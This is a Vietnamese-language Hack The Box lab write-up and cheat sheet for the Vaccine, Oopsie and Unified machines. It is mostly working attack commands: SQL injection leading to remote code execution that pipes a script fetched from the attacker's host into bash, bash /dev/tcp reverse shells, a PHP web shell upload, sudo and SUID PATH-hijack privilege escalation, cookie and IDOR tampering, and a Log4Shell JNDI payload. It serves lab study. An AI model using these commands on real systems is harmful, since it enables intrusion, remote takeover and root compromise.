# HTB WRITEUP

## LIST SOLVED MACHINE:
###  Starting point:
|___Vaccine: very easy


CHEAT SHEET TỔNG HỢP — Kinh nghiệm từ các bài đã làm
1. RECON
bash



nmap -sV -sC -p- <IP>                    # quét port + version
whatweb http://<IP>                      # fingerprint web
gobuster dir -u http://<IP> -w /usr/share/wordlists/dirb/common.txt
# với HTB Starting Point hay dùng:
gobuster dir -u http://<IP> -w /usr/share/seclists/Discovery/Web-Content/quickhits.txt
Thứ tự tư duy khi vào 1 bài:

Quét port → web? → enumerate thư mục ẩn (/cdn-cgi/login/, /uploads/...)
Đọc kỹ mọi trang: form login? comment? JS lộ gì? cookie gì?
Đăng nhập được không → nếu không → exploit login (SQLi, default cred, IDOR)
2. CÁC LỖI ĐÃ GẶP
SQL Injection (Vaccine — dashboard.php?search=)



Payload cơ bản:  search=A' AND 1=1-- -
sqlmap: sqlmap -u "URL" --cookie="PHPSESSID=..." --batch --dump
        → thêm --dbms=postgresql, --os-shell (thường fail vì thiếu stacked → làm tay)
Stacked queries + RCE qua COPY PROGRAM (PostgreSQL superuser)



http://IP/dashboard.php?search=A';COPY (SELECT '') TO PROGRAM 'curl http://<IP-kali>:8000/shell.sh | bash'-- -
URL-encode: ' → %27   ; → %3B   space → %20   ( → %28   ) → %29
nc bản OpenBSD (Ubuntu 20.04) KHÔNG có -e → lỗi exit code 1 → dùng bash /dev/tcp: bash -c "bash -i >& /dev/tcp/IP/PORT 0>&1" hoặc download script bằng curl/wget
Nhớ: restart service sau khi sửa config mới có hiệu lực (systemctl restart postgresql@11-main)
Sudo misconfig → GTFOBins (Vaccine)



sudo -l  →  postgres ALL=(ALL) NOPASSWD: /usr/bin/vi
sudo /usr/bin/vi /etc/postgresql/11/main/pg_hba.conf
# trong vi: Esc rồi :!bash   → root shell
Nguyên lý: sudo chạy vi với UID 0 → :!cmd spawn process con thừa hưởng UID 0. Các binary tương tự: less, more, man, find, awk, python, git — tra gtfobins.github.io.

Cookie auth bypass + IDOR (Oopsie)



Cookie: user=<id>; role=guest  →  role=admin
→ bruteforce user=1..10000:
ffuf -u "http://IP/cdn-cgi/login/admin.php" -H "Cookie: user=FUZZ; role=guest" \
     -w users.txt -fc 302 -t 100
seq 1 10000 > users.txt
Response sai = 302 redirect → filter -fc 302
Unrestricted File Upload (Oopsie)
Không validate gì cả → upload thẳng PHP shell:
bash



cp /usr/share/webshells/php/php-reverse-shell.php .   # sửa $ip, $port
nc -lvnp 4444        # listener TRƯỚC
# upload qua trang admin, rồi trigger:
curl http://IP/uploads/shell.php
2 kiểu webshell: reverse shell (kết nối ngược về nc listener) vs cmd shell (<?php system($_GET['cmd']);?> → curl "URL?cmd=id")
Credential harvesting
Đọc file config web: db.php, config.php trong thư mục web (/var/www/html/...) → mật khẩu user khác → su robert / SSH
SUID PATH Hijack (Oopsie → root)



find / -perm -4000 2>/dev/null        # tìm SUID → /usr/bin/bugtracker
Binary gọi cat không có đường dẫn đầy đủ → shell tìm theo PATH trái→phải:

bash



echo '/bin/sh' > /tmp/cat; chmod +x /tmp/cat
export PATH=/tmp:$PATH      # /tmp được check TRƯỚC /bin → chạy cat giả = sh của ta
/usr/bin/bugtracker         # SUID root → sh của ta chạy với UID 0 → root
Sau khi vào shell: cat của ta bị recursion → dùng /bin/cat /root/root.txt (full path)
Shell khó dùng (dash, không pty) → upgrade: python3 -c 'import pty; pty.spawn("/bin/bash")'
3. LOG4SHELL (Unified — port 8443 UniFi)



Payload: ${jndi:ldap://domain-cua-ban.dnslog.cn:1389/o=tomcat}
${} = Log4j lookup | jndi: = tra cứu qua LDAP/RMI/DNS (gọi ra ngoài)
dnslog.cn = dịch vụ ghi DNS query → thấy query = confirm dính CVE-2021-44228
bash



# exploit EDB 50590 (leak env) / 50641 (RCE full):
python3 50590.py -t "https://IP:8443/manage/account/login?redirect=%2Fmanage" \
  -eh <IP-kali-tun0>
# LỖI THƯỜNG GẶP:
# - SyntaxError string bị cắt (file EDB hỏng sẵn) → sửa tay nối dòng
# - TypeError 'str' cannot be integer → thêm type=int vào argparse listen-port
# - SSL self-signed → thêm verify=False + urllib3.disable_warnings()
4. TOOL & TIP TỔNG HỢP


Việc	Lệnh
Listener	nc -lvnp 4444
Host file	python3 -m http.server 8000
IP VPN	ip a show tun0
Tìm exploit	searchsploit <tên> <version> ; exploit-db.com ; GitHub "CVE-xxxx PoC"
Brute force nhanh	ffuf -t 100, -fc 302, -fs <size>, -fr <regex>
Shell upgrade	python3 -m pty + stty raw -echo; export TERM=xterm
Sửa file config	nhớ restart service sau khi sửa
5. TỪ VỰNG NHANH
CVE = mã định danh lỗ hổng (không chứa code). Exploit/PoC = code khai thác (thường python)
SUID = bit cho phép chạy file với quyền của chủ file (root)
GTFOBins = danh sách binary có shell escape
IDOR = truy cập object của người khác bằng cách đổi id/cookie
Stacked queries = nhiều SQL statement trong 1 request (; ngăn cách)
Reverse shell = target kết nối về máy mình; Bind shell = target mở port chờ mình vào
6. CHECKLIST KHI KỀT MỘT MÁY



Foothold (www-data/postgres) → sudo -l → SUID find → crontab -l → ls -la /home/*
→ cat web config (db.php) → lịch sử bash → đọc user.txt → escalate → root.txt
Chúc thi tốt — nhớ quy trình: enum kỹ → hiểu lỗi → exploit tay khi tool fail → đọc output lỗi (nó luôn nói thiếu gì).